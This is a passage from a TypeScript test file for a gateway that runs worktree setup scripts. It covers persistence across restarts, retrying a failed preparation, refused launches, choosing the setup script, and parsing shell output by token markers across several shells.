          const { rpc } = yield* pairAndConnect(mend, "KEEP");
          yield* saveSetup(rpc);
        }),
      ).pipe(Effect.provide(gatewayTestLayer(mend.url, statePath)));
      yield* Effect.scoped(
        Effect.gen(function* () {
          const { rpc } = yield* pairAndConnect(mend, "KEPT");
          const kept = yield* projectScripts(rpc);
          assert.deepStrictEqual(
            kept?.map((script) => script.command),
            ["pnpm install"],
          );
          const other = yield* pairAndConnect(mend, "OTHER", {
            id: "user-2",
            name: "Grace",
            email: "grace@example.com",
          });
          assert.deepStrictEqual(yield* projectScripts(other.rpc), []);
        }),
      ).pipe(Effect.provide(gatewayTestLayer(mend.url, statePath)));
    });
  });
});

describe("a preparation across a restart", () => {
  it.live("fails what a restart cut short as a preparation, and its retry prepares again", () => {
    const statePath = join(mkdtempSync(join(tmpdir(), "t3-gateway-setup-")), "state.sqlite");
    return Effect.gen(function* () {
      const mend = yield* startFakeMend;
      mend.workbench.addProject("project-1", "mend");
      mend.tty.scripts.set("pnpm install", { lines: ["fetching"], exitCode: "hang" });
      yield* Effect.scoped(
        Effect.gen(function* () {
          const { rpc } = yield* pairAndConnect(mend, "BEFORE");
          yield* saveSetup(rpc, { async: false });
          yield* rpc[ORCHESTRATION_V2_WS_METHODS.launchThread](launchInput());
          yield* eventually(() => mend.tty.scriptRuns.length === 1, "the setup script");
        }),
      ).pipe(Effect.provide(gatewayTestLayer(mend.url, statePath)));

      mend.tty.scripts.set("pnpm install", { lines: ["Done"], exitCode: 0 });
      yield* Effect.scoped(
        Effect.gen(function* () {
          const { rpc } = yield* pairAndConnect(mend, "AFTER");
          const projection = yield* rpc[ORCHESTRATION_V2_WS_METHODS.getThreadProjection]({
            threadId: THREAD,
          });
          const run = projection.runs[0];
          assert.strictEqual(run?.status, "failed");
          assert.deepStrictEqual(run?.workspacePreparation, { type: "worktree", baseRef: "main" });
          const error = projection.turnItems.find((item) => item.type === "error");
          assert.strictEqual(
            error?.type === "error" ? error.failure.code : null,
            ORCHESTRATION_V2_WORKSPACE_PREPARATION_FAILURE_CODE,
          );
          if (run === undefined) return;
          yield* rpc[ORCHESTRATION_V2_WS_METHODS.dispatchCommand]({
            type: "prepared-run.retry",
            commandId: commandId(),
            threadId: THREAD,
            runId: run.id,
          });
          yield* eventually(() => calls(mend, "POST", "/turns").length === 1, "the opening turn");
        }),
      ).pipe(Effect.provide(gatewayTestLayer(mend.url, statePath)));
    });
  });
});

describe("the hand-off", () => {
  const SESSION: BearerSession = {
    sessionId: AuthSessionId.make("bearer-1"),
    tokenHash: "hash",
    deviceToken: "mdt_token",
    mendUser: { id: "user-1", name: "Ada", email: "ada@example.com" },
    mendDeviceId: "device-1",
    scopes: [],
    client: { label: null, deviceType: "desktop", os: null },
    issuedAt: 0,
    expiresAt: Number.MAX_SAFE_INTEGER,
    revokedAt: null,
  };

  // The launch is refused as one already under way (an older Mend's 422) or as the agent already
  // up (SLNT-167's 409): either way the setup goes on to type its script.
  it.effect.each([
    { status: 422, tag: null },
    { status: 409, tag: "SessionAgentLive" },
  ])(
    "hands nothing off when the shell does not take the typed script ($status)",
    ({ status, tag }) =>
      Effect.gen(function* () {
        const scope = yield* Scope.Scope;
        const mend = gateDeviceCalls(
          mendPiecesOf({
            ...unreachableMend,
            launchProtocol: () =>
              Effect.fail(
                new MendCommandRefused({
                  operation: "POST /api/sessions/:id/launch",
                  status,
                  tag,
                  detail: null,
                }),
              ),
          }),
          () => Effect.void,
        );
        const real = makeTerminals({
          mend,
          mendUrl: new URL("http://127.0.0.1:0"),
          webSocket: noWebSocket,
          threadSession: () => Effect.succeed(null),
        });
        const terminals: Terminals = {
          ...real,
          open: (_session, input) =>
            Effect.succeed({
              threadId: input.threadId,
              terminalId: input.terminalId,
              cwd: input.cwd ?? "/workspace",
              worktreePath: null,
              status: "running",
              pid: null,
              history: "",
              exitCode: null,
              exitSignal: null,
              label: "shell",
              updatedAt: "2026-10-17T12:00:00.000Z",
            }),
          processOf: () => "process-1",
          write: (input) => real.write(input),
        };
        const settled: PreparationOutcome[] = [];
        const setups = makeWorktreeSetups(scope);
        yield* setups.begin({
          threadId: "thread-1",
          branch: null,
          baseRef: "main",
          stages: ["setup-script", "agent"],
        });
        yield* prepareWorktree(
          {
            mend,
            terminals,
            setups,
            worktreeOf: () =>
              Effect.succeed({ worktreeId: "worktree-1", worktreePath: "/workspace" }),
            setupScriptOf: () =>
              Effect.succeed({
                id: "install",
                name: "Install",
                command: "pnpm install",
                icon: "configure",
                runOnWorktreeCreate: true,
              }),
            launchUnderWay: () => Effect.succeed("2026-10-17T12:00:00.000Z"),
            refresh: () => Effect.void,
            setupProcessOpened: () => Effect.void,
            settle: (_preparation, failure) => Effect.sync(() => settled.push(failure)),
            launchAnswered: () => Effect.void,
            cancelled: () => Effect.succeed(false),
            awaitAgent: () => Effect.succeed({ kind: "running" }),
          },
          {
            session: SESSION,
            threadId: "thread-1",
            sessionId: "session-1",
            projectId: "project-1",
            runId: "run-1",
            options: {},
            staleProcessId: null,
          },
        );
        assert.deepStrictEqual(settled, [
          { kind: "failed", reason: "The gateway could not type the setup script." },
        ]);
      }),
  );
});

const action = (name: string, runOnWorktreeCreate: boolean): ProjectScript => ({
  id: name.toLowerCase(),
  name,
  command: `pnpm ${name.toLowerCase()}`,
  icon: "play",
  runOnWorktreeCreate,
});

describe("the setup script's source and output", () => {
  it("runs the first action marked to run on a new worktree, and says why a t3.json one did not", () => {
    assert.strictEqual(
      setupScriptOf([action("Lint", false), action("Install", true), action("Seed", true)])?.name,
      "Install",
    );
    assert.isNull(setupScriptOf([action("Lint", false)]));
    assert.strictEqual(
      unimportedReasonOf(t3json({})),
      `t3.json's "Install" did not run: import it from Actions › From t3.json to run it on new worktrees.`,
    );
    assert.strictEqual(unimportedReasonOf(null), "None of your actions runs on a new worktree.");
    assert.strictEqual(
      unimportedReasonOf("{ not json"),
      "None of your actions runs on a new worktree.",
    );
    assert.strictEqual(
      unimportedReasonOf(JSON.stringify({ scripts: [] })),
      "None of your actions runs on a new worktree.",
    );
  });

  const shellsOnPath = ["bash", "zsh", "fish", "dash", "sh"].flatMap((name) => {
    const found = spawnSync("sh", ["-c", `command -v ${name}`], { encoding: "utf8" });
    return found.status === 0 ? [{ name, path: found.stdout.trim() }] : [];
  });
  const posixShell = shellsOnPath.find((shell) => shell.name === "bash") ?? shellsOnPath[0];
  const SCRIPT = [
    `printf 'quote %s\n' "it's"`,
    `cat <<'EOF'`,
    `heredoc $HOME stays`,
    `EOF`,
    `echo "back\\slash" # a comment at the end`,
    `echo "root=$T3CODE_PROJECT_ROOT"`,
    `exit 3`,
  ].join("\n");

  it.each(shellsOnPath.map((shell) => [shell.name, shell.path] as const))(
    "runs a script typed into %s and reads back only its lines and its exit",
    (_name, path) => {
      const token = "tok3n";
      const line = setupCommandLineOf(SCRIPT, token);
      const cwd = mkdtempSync(join(tmpdir(), "t3-gateway-wrapper-"));
      const typed = spawnSync(path, ["-c", line.replace(/\r$/, "")], {
        cwd,
        encoding: "utf8",
        env: {
          PATH: process.env["PATH"] ?? "",
          HOME: "/home/nobody",
          SHELL: posixShell?.path ?? "sh",
        },
      });
      const read = setupOutputReader(token)(`${line}\r\n${typed.stdout}`);
      assert.deepStrictEqual(read.lines, [
        "quote it's",
        "heredoc $HOME stays",
        "back\\slash",
        `root=${realpathSync(cwd)}`,
      ]);
      assert.strictEqual(read.exitCode, 3);
    },
  );

  const fish = shellsOnPath.find((shell) => shell.name === "fish");
  it.skipIf(fish === undefined)("runs the script under the workspace's own shell: fish", () => {
    const token = "fishy";
    const line = setupCommandLineOf(
      "set -l greeting hello\necho $greeting from fish\nexit 4",
      token,
    );
    const typed = spawnSync(fish?.path ?? "fish", ["-c", line.replace(/\r$/, "")], {
      encoding: "utf8",
      env: { PATH: process.env["PATH"] ?? "", SHELL: fish?.path ?? "fish" },
    });
    const read = setupOutputReader(token)(typed.stdout);
    assert.deepStrictEqual(read.lines, ["hello from fish"]);
    assert.strictEqual(read.exitCode, 4);
  });

  it("reads the script's own lines and its exit, never the shell's echo of what was typed", () => {
    const token = "abc123";
    const line = setupCommandLineOf("pnpm install\necho done", token);
    const read = setupOutputReader(token);
    // A shell echoes the typed line after its prompt; a line editor may draw a space as a cursor
    // move, which stripping removes, so the echo is fed with its spaces gone too.
    const echo = read(`$ ${line.replace(/\r$/, "")}\r\n${line.replaceAll(" ", "\x1b[C")}\r\n`);
    assert.deepStrictEqual(echo.lines, []);
    assert.isUndefined(echo.exitCode);
    const output = read(
      `__T3_SETUP_START__${token}\r\n\x1b[32mProgress: resolved 12\x1b[0m\r\nProgress: resolved 40\rdone\r\n`,
    );
    assert.deepStrictEqual(output.lines, [
      "Progress: resolved 12",
      "Progress: resolved 40",
      "done",
    ]);
    assert.isUndefined(read("__T3_SETUP_DONE__other:0\r\n").exitCode);
    assert.strictEqual(read(`\r\n__T3_SETUP_DONE__${token}:3\r\n$ `).exitCode, 3);
  });
});
